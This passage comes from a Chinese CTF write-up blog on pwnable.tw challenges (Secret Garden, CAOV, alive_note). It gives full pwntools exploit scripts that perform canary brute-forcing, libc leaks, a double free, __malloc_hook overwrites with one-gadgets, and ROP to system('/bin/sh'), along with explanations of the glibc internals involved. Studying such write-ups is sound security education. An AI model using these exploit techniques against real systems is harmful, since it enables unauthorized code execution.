			login(canary+p8(i)+'\x00')
			if io.recvuntil('!\n')[-9:] == 'uccess !\n':
				canary+=p8(i)
				break
	canary
	login2()
	login('\x00'+'a'*0x47)
	copy('a'*0x3f)
	payload='aaaaaaaa'
	for j in range(6):
		login2()
		for i in range(0xff):
			if i == 10 or i == 0:
				continue
			login(payload+p8(i)+'\x00')
			if io.recvuntil('!\n')[-9:] == 'uccess !\n':
				payload+=p8(i)
				break
	IOsetbuf=u64(payload[-6:].ljust(8,'\x00'))-9
	libc_base=IOsetbuf-libc.symbols['_IO_file_setbuf']
	print('libc_base',hex(libc_base))
	system=libc_base+libc.symbols['system']
	binsh=libc_base+libc.search('/bin/sh').next()
	print('binsh',hex(binsh))
	pop_rdi=libc_base+libc.search(asm('pop rdi\nret')).next()
	login2()
	login('\x00'+'a'*0x3f+canary[:8]+canary[8:16]+'aaaaaaaa'*5+p32(system&0xffffffff)+p16((system>>32)&0xffff)+'\n')
	copy('a'*0x3f)

	login2()
	login('\x00'+'a'*0x3f+canary[:8]+canary[8:16]+'aaaaaaaa'*4+'aaaaaaa'+'\n')
	copy('a'*0x3f)

	login2()
	login('\x00'+'a'*0x3f+canary[:8]+canary[8:16]+'aaaaaaaa'*4+p32(binsh&0xffffffff)+p16((binsh>>32)&0xffff)+'\n')
	copy('a'*0x3f)

	login2()
	login('\x00'+'a'*0x3f+canary[:8]+canary[8:16]+'aaaaaaaa'*3+'aaaaaaa'+'\n')
	copy('a'*0x3f)

	login2()
	login('\x00'+'a'*0x3f+canary[:8]+canary[8:16]+'aaaaaaaa'*3+p32(pop_rdi&0xffffffff)+p16((pop_rdi>>32)&0xffff)+'\n')
	copy('a'*0x3f)

	#gdb.attach(io)
	io.sendlineafter('>> ','2')
	io.interactive()
exp()
```

### 9.Secret Garden

题目的漏洞点挺简单的，就是free后指针未置0

![image-20211108110017579](https://abf1ag.github.io/.io//image-20211108110017579.png)

因此可以double free，打__malloc_hook指针，设置为onegadget，因为gadget需要满足一定的条件，由于栈中的数据不理想，利用realloc调栈也没有办法满足条件，所以在这里我们利用malloc错误时会调用`malloc_printerr`函数。

```
if (__builtin_expect ((uintptr_t) p > (uintptr_t) -size, 0)
    || __builtin_expect (misaligned_chunk (p), 0))
  {
    errstr = "free(): invalid pointer";
  errout:
    if (!have_lock && locked)
      (void) mutex_unlock (&av->mutex);
    malloc_printerr (check_action, errstr, chunk2mem (p), av);
    return;
  }
```

接着调用`__libc_message`函数

```
static void
malloc_printerr (int action, const char *str, void *ptr, mstate ar_ptr)
{
  /* Avoid using this arena in future.  We do not attempt to synchronize this
     with anything else because we minimally want to ensure that __libc_message
     gets its resources safely without stumbling on the current corruption.  */
  if (ar_ptr)
    set_arena_corrupt (ar_ptr);

  if ((action & 5) == 5)
    __libc_message (action & 2, "%s\n", str);
  else if (action & 1)
    {
      char buf[2 * sizeof (uintptr_t) + 1];

      buf[sizeof (buf) - 1] = '\0';
      char *cp = _itoa_word ((uintptr_t) ptr, &buf[sizeof (buf) - 1], 16, 0);
      while (cp > buf)
        *--cp = '0';

      __libc_message (action & 2, "*** Error in `%s': %s: 0x%s ***\n",
                      __libc_argv[0] ? : "<unknown>", str, cp);
    }
  else if (action & 2)
    abort ();
}
```

接着调用`BEFORE_ABORT`，且定义如下：

```
void
__libc_message (int do_abort, const char *fmt, ...)
···
···
  if (do_abort)
    {
      BEFORE_ABORT (do_abort, written, fd);

      /* Kill the application.  */
      abort ();
    }
···
···
#define BEFORE_ABORT		backtrace_and_maps
```

因此又调用了`backtrace_and_maps`,函数调用了`__backtrace`

```
static void
backtrace_and_maps (int do_abort, bool written, int fd)
{
  if (do_abort > 1 && written)
    {
      void *addrs[64];
#define naddrs (sizeof (addrs) / sizeof (addrs[0]))
      int n = __backtrace (addrs, naddrs);#调用__backtrace
      if (n > 2)
        {
#define strnsize(str) str, strlen (str)
#define writestr(str) write_not_cancel (fd, str)
          writestr (strnsize ("======= Backtrace: =========\n"));
          __backtrace_symbols_fd (addrs + 1, n - 1, fd);

          writestr (strnsize ("======= Memory map: ========\n"));
          int fd2 = open_not_cancel_2 ("/proc/self/maps", O_RDONLY);
          char buf[1024];
          ssize_t n2;
          while ((n2 = read_not_cancel (fd2, buf, sizeof (buf))) > 0)
            if (write_not_cancel (fd, buf, n2) != n2)
              break;
          close_not_cancel_no_status (fd2);
        }
    }
}
```

`__backtrace`函数定义如下，发现其调用了`__libc_once (once, init);`

```
int
__backtrace (void **array, int size)
{
  struct trace_arg arg = { .array = array, .cfa = 0, .size = size, .cnt = -1 };

  if (size <= 0)
    return 0;

#ifdef SHARED
  __libc_once_define (static, once);

  __libc_once (once, init);
  if (unwind_backtrace == NULL)
    return 0;
#endif

  unwind_backtrace (backtrace_helper, &arg);

  /* _Unwind_Backtrace seems to put NULL address above
     _start.  Fix it up here.  */
  if (arg.cnt > 1 && arg.array[arg.cnt - 1] == NULL)
    --arg.cnt;
  return arg.cnt != -1 ? arg.cnt : 0;
}
```

__libc_once (once, init);中的init如下，调用了__libc_dlopen (“libgcc_s.so.1”)，又因为__libc_dlopen (“libgcc_s.so.1”)这个函数需要malloc为它分配内存，因此又会调用malloc

```
static void
init (void)
{
  libgcc_handle = __libc_dlopen ("libgcc_s.so.1");

  if (libgcc_handle == NULL)
    return;

  unwind_backtrace = __libc_dlsym (libgcc_handle, "_Unwind_Backtrace");
  unwind_getip = __libc_dlsym (libgcc_handle, "_Unwind_GetIP");
  if (unwind_getip == NULL)
    unwind_backtrace = NULL;
  unwind_getcfa = (__libc_dlsym (libgcc_handle, "_Unwind_GetCFA")
		  ?: dummy_getcfa);
}
```

整个调用关系如下图

![image-20211108114616202](https://abf1ag.github.io/.io//image-20211108114616202.png)

可以看见这时候会先执行malloc_hook，可以看见栈上有大量的0，满足了onegadget的要求。

![image-20211108114744647](https://abf1ag.github.io/.io//image-20211108114744647.png)

exp：

```
from pwn import *
#io=process('./secretgarden',env={'LD_PRELOAD':'./libc_64.so.6'})
io=remote('chall.pwnable.tw' ,10203)
#io=process('./secretgarden')
elf=ELF('./secretgarden')
libc=ELF('./libc_64.so.6')
#libc=ELF('./libc-2.23.so')
context.log_level='debug'

def add(length,name,color):
	io.sendlineafter('choice : ','1')
	io.sendlineafter('Length of the name :',str(length))
	io.sendafter('name of flower :',name)
	io.sendlineafter('color of the flower :',color)

def show():
	io.sendlineafter('choice : ','2')

def dele(index):
	io.sendlineafter('choice : ','3')
	io.sendlineafter('Which flower do you want to remove from the garden:',str(index))

def exp():
	add(0x98,'0','0')
	add(0x18,'1','1')
	dele(0)
	add(0x68,'a'*8,'0')
	show()
	malloc_hook=u64(io.recvuntil('\x7f')[-6:].ljust(8,'\x00'))-88-16
	libc_base=malloc_hook-libc.symbols['__malloc_hook']
	realloc=libc_base+libc.symbols['__libc_realloc']
	print('libc_base',hex(libc_base))
	onegadget=[0x45216,0x4526a,0xcc543,0xcc618,0xef6c4,0xef6d0,0xf0567,0xf5b10,0xf0897]

	add(0x68,'2','2')
	add(0x68,'3','3')
	dele(2)
	dele(3)
	dele(2)
	add(0x68,p64(malloc_hook-0x23),'2')
	add(0x68,'3','3')
	add(0x68,'4','4')
	add(0x68,'a'*(0x13)+p64(onegadget[8]+libc_base),'5')
	dele(4)

	#gdb.attach(io,gdb_args=["-d","../../../pwndbg/glibc-2.23/malloc"])
	dele(4)
	#io.sendlineafter('choice : ','1')
	io.interactive()
exp()
```

### 10.CAOV

近段时间遇到了好多C++pwn题，但由于太菜，每次都看不懂，因此想在网上找C++pwn题的源码对照ida学习c++pwn，但网上的这种资料太少,四处碰壁后还是靠企鹅才找到了源码。以下是源码。

```
/* g++ -std=c++11 -Wl,-z,relro,-z,now -o caov caov.cpp */

#include <bits/stdc++.h>
#include <unistd.h>

using namespace std;

class Data;

Data *D;
char name[160];

class Data
{
    public:
        Data():key(NULL) , value(0), change_count(0){ init_time(); }
        Data(string k, int v)
        {
            key = new char[k.length() + 1];
            strcpy(key, k.c_str());
            value = v;
            change_count = 0;
            update_time();
        }
        Data(const Data &obj)
        {
            key = new char[strlen(obj.key)+1];
            strcpy(key, obj.key);
            value = obj.value;
            change_count = obj.change_count;
            year  = obj.year;
            month = obj.month;
            day   = obj.day;
            hour  = obj.hour;
            min   = obj.min;
            sec   = obj.sec;
        }
        Data operator=(const Data &rhs)
        {
            key = new char[strlen(rhs.key)+1];
            strcpy(key, rhs.key);
            value = rhs.value;
            change_count = rhs.change_count;
            year  = rhs.year;
            month = rhs.month;
            day   = rhs.day;
            hour  = rhs.hour;
            min   = rhs.min;
            sec   = rhs.sec;
        }
        void edit_data()
        {
            if(change_count == 10)
            {
                cout << "You can only edit your data 10 times at most." << endl;
                cout << "Bye ._.\\~/" << endl;
                exit(0);
            }
            int old_len = strlen(key);
            unsigned int new_len = 0;
            cout << "New key length: ";
            cin  >> new_len;
            getchar();
            if(new_len == 0 || new_len > 1000)
            {
                cout << "Invalid key length" << endl;
                return;
            }
            if (new_len > old_len) key = new char[new_len+1];
            set_data(new_len);
            change_count += 1;
        }
        void set_data(unsigned int n)
        {
            cout << "Key: ";
            cin.getline(key, n+1); // read n byte + 1 null byte ( auto append )
            cout << "Value: ";
            cin >> value;
            getchar();
            update_time();
        }
        void update_time()
        {
            time_t cur_time = time(NULL);
            struct tm *now = localtime(&cur_time);
            year = now->tm_year + 1900;
            month = now->tm_mon + 1;
            day = now->tm_mday;
            hour = now->tm_hour;
            min = now->tm_min;
            sec = now->tm_sec;
        }
        void info()
        {
            cout << "Key: " << key << endl;
            cout << "Value: " << value << endl;
            cout << "Edit count: " << change_count << endl;
            cout << "Last update time: ";
            printf("%d-%d-%d %d:%d:%d\n", year, month, day, hour, min, sec);
        }
        ~Data()
        {
            delete[] key;
            key = nullptr;
            value = 0;
            change_count = 0;
            init_time();
        }

    private:
        char *key;
        long value;
        long change_count;
        int year;
        int month;
        int day;
        int hour;
        int min;
        int sec;
        void init_time()
        {
            year  = 0;
            month = 0;
            day   = 0;
            hour  = 0;
            min   = 0;
            sec   = 0;
        }
};

void set_name()
{
    char tmp[160]={};
    char c;
    cout << "Enter your name: ";
    int cnt = 0;
    while(1)
    {
        int len = read(0, &c, 1);
        if(len != 1)
        {
            cout << "Read error" << endl;
            exit(-1);
        }
        tmp[cnt++] = c;
        if(c == '\n' || cnt == 150)
        {
            tmp[cnt-1] = '\0';
            break;
        }
    }
    memcpy(name, tmp, cnt);
}

void edit()
{
    Data old;
    old = *D;
    D->edit_data();
    cout << "\nYour data info before editing:" << endl;
    old.info();
    cout << "\nYour data info after editing:" << endl;
    D->info();
}

void playground()
{
    int choice = 0;
    while(1)
    {
        cout << "\nMenu" << endl;
        cout << "1. Show name & data" << endl;
        cout << "2. Edit name & data" << endl;
        cout << "3. Exit" << endl;
        cout << "Your choice: ";
        cin >> choice;
        getchar();
        switch(choice)
        {
            case 1:
                cout << "\nYour name is : "<< name << endl;
                cout << "Your data :" << endl;
                D->info();
                break;
            case 2:
                set_name();
                edit();
                break;
            case 3:
                cout << "Bye !" << endl;
                return;
            default:
                cout << "Invalid choice !" << endl;
                exit(0);
        }
    }
}

int main(int argc, char *argv[])
{
    setvbuf(stdin,0, 2, 0);
    setvbuf(stdout,0, 2, 0);
    setvbuf(stderr,0, 2, 0);

    string k;
    long v;

    set_name();
    cout << "Hello ! " << name << " !" << endl;
    cout << "Welcome to Simple key-value DB playground !" << endl;
    cout << "Please input a key: ";
    cin >> k;
    cout << "Please input a value: ";
    cin >> v;

    D = new Data(k, v);
    cout << "Data create success !" << endl;
    cout << "Now you can play with your data ^_^" << endl;

    playground();

    return 0;
}
```

本题的漏洞点在dele的指针是我们可以控制的

![image-20211123170418374](https://abf1ag.github.io/.io//image-20211123170418374.png)

可以看到v4距离ebp0x50的位置

![image-20211123170522368](https://abf1ag.github.io/.io//image-20211123170522368.png)

和他共用一个栈帧的函数其中src是我们可控的，也就是说v4可控，因此我们就能够伪造chunk了。

![image-20211123170611044](https://abf1ag.github.io/.io//image-20211123170611044.png)

exp：

```
from pwn import *
#io=process('./caov')
io=remote('chall.pwnable.tw',10306)
elf=ELF('./caov')
#libc=elf.libc
libc=ELF('./libc_64.so.6')
context.log_level='debug'

def add(name,key,value):
	io.sendlineafter('Enter your name: ',name)
	io.sendlineafter('input a key: ',key)
	io.sendlineafter('input a value: ',value)

def edit(name,length,key,value):
	io.sendlineafter('Your choice: ','2')
	io.sendlineafter('Enter your name: ',name)
	io.sendlineafter('New key length: ',str(length))
	io.sendafter('Key: ',key)
	io.sendlineafter('Value: ',value)

def show():
	io.sendlineafter('Your choice: ','1')

def exp():
	add('f1ag','a'*0x10,'10')
	payload=p64(0)+p64(0x71)
	payload=payload.ljust(0x60,'\x00')
	edit(payload+p64(0x6032d0)*2+p64(0)+p64(0x21),0x7,'b\n','20')
	edit(p64(0)+p64(0x71)+p64(0x603288-3),0x67,'c\n','30')
	edit(p64(0)+p64(0x71)+p64(0)*6+p64(0x603280)+p64(0x10),0x67,'a'*0xb+p64(0x603300)+'\n','30')
	addr=u64(io.recvuntil('\x7f')[-6:].ljust(8,'\x00'))
	libc_base=addr-libc.symbols['_IO_2_1_stderr_']
	print('libc_base',hex(libc_base))
	free_hook=libc_base+libc.symbols['__free_hook']
	system=libc_base+libc.symbols['system']
	malloc_hook=libc_base+libc.symbols['__malloc_hook']
	gadget=[0x45216,0x4526a,0xef6c4,0xf0567]

	payload=p64(0)+p64(0x71)+p64(0)*6+p64(0x603280)+p64(0x10)+p64(0)
	payload=payload.ljust(0x60,'\x00')
	edit(payload+p64(0x6032d0)*2+p64(0)+p64(0x21),0x10,'\n','20')
	edit(p64(0)+p64(0x71)+p64(malloc_hook-0x23),0x67,'\n','1')
	#gdb.attach(io)
	edit(p64(0)+p64(0x71),0x67,'a'*0x13+p64(gadget[2]+libc_base)+'\n','2')
	io.interactive()
exp()
```

### 11.alive_note

输入更加严格，只允许数字大小写字母，并且利用jne连接shellcode，为了简化操作，构造出read函数，输入shellcode执行。关键在于构造`int 80`即`\xcd\x80`,巧妙方法利用0-1=0xff构造出大于0x80的数字以用来异或。
